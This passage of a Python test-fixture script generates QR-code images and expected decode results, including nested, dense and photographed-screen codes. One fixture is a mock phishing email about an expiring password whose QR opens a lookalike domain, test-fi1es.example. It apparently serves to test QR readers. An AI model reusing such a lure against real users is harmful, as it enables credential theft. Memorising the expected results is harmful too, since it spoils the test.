    draw.text((40, 80 + i * 28), line, font=ImageFont.load_default(18), fill=(60, 60, 60))
draw.line([(40, 170), (860, 170)], fill=(220, 220, 220), width=2)
for i, line in enumerate(('Your password for test-files.example expires in 2 hours.', 'Scan the code with your phone to keep access:',
                          'test-files.example/it/password-reset')):
    draw.text((40, 190 + i * 30), line, font=ImageFont.load_default(20), fill=(20, 20, 20) if i < 2 else (20, 80, 200))
email.paste(render(matrix(qr(lookalike, error='m')), scale=5), (40, 300))
draw.text((40, 600), 'IT Service Desk, Test Files AS', font=ImageFont.load_default(14), fill=(120, 120, 120))
save(email, 'qr/scene/email_screenshot_qr_lookalike_url.png', lookalike)
expected['qr/scene/email_screenshot_qr_lookalike_url.png']['note'] = 'text says test-files.example, the QR opens test-fi1es.example'

outer_url, inner_url = 'https://test-files.example/outer', 'https://test-files.example/inner'
outer = render(matrix(qr(outer_url, version=10, error='h')), scale=10)
inner = render(matrix(qr(inner_url, version=2, error='l')), scale=4, border=2)
outer.paste(inner, ((outer.width - inner.width) // 2, (outer.height - inner.height) // 2))
save(outer, 'qr/scene/nested_qr_in_qr.png', outer_url)
expected['qr/scene/nested_qr_in_qr.png'].update({'inner content': inner_url, 'note': 'outer version 10-H, inner version 2-L pasted in the centre (~4 % of the area)'})

dense_text = (' '.join((repo / 'archive_compressed' / '_sourcefiles' / 'lorem1.txt').read_text().split()) + ' ') * 8
dense_text = dense_text[:2900]
dense = matrix(qr(dense_text, version=40, error='l', mode='byte'))
screen_modules = np.pad(dense, 4)
pixels = np.kron(~screen_modules, np.ones((3, 3), dtype=bool))  # 3x3 screen pixels per module, True = lit
sub = np.zeros((pixels.shape[0] * 3, pixels.shape[1] * 3, 3), dtype=np.uint8)
for channel in range(3):  # RGB stripe sub-pixels with a dark gap row: the moiré source when photographed
    sub[:, channel::3, channel] = np.repeat(np.repeat(pixels, 3, axis=0), 3, axis=1)[:, channel::3] * 235
sub[2::3] //= 4
screen = Image.fromarray(sub)
for name, corners in (('moderate_angle', [(260, 140), (1380, 220), (1330, 1080), (220, 1000)]),
                      ('steep_angle', [(420, 120), (1240, 260), (1260, 1060), (380, 1150)])):
    photo = perspective(screen, corners, (1600, 1200), fill=(18, 18, 20)).filter(ImageFilter.GaussianBlur(1.2))
    noisy = np.clip(np.array(photo, dtype=np.int16) + np.random.default_rng(40).normal(0, 6, (1200, 1600, 3)).round().astype(np.int16), 0, 255)
    save(Image.fromarray(noisy.astype(np.uint8)), f'qr/scene/version_40_on_screen_photographed_{name}.jpg', dense_text, quality=85)
    expected[f'qr/scene/version_40_on_screen_photographed_{name}.jpg']['note'] = (
        'version 40-L (177 modules, 2900 bytes) on an RGB-stripe screen, 9 sub-pixel columns per module, perspective, blur 1.2, noise')

# What zxing-cpp decodes (plain text, denoise on), as a reference reader result; null = not a raster image Pillow opens

for name, entry in sorted(expected.items()):
    path = barcode / name
    try:
        image = Image.open(path)
        image.load()
    except (OSError, Image.UnidentifiedImageError):
        entry['zxing_cpp'] = None
        continue
    results = zxingcpp.read_barcodes(image.convert('RGB'), text_mode=zxingcpp.TextMode.Plain, try_denoise=True)
    entry['zxing_cpp'] = [{'format': str(result.format).removeprefix('BarcodeFormat.'), 'text': result.text} for result in results]

(barcode / 'expected.json').write_text(json.dumps(dict(sorted(expected.items())), indent=2, ensure_ascii=False) + '\n')
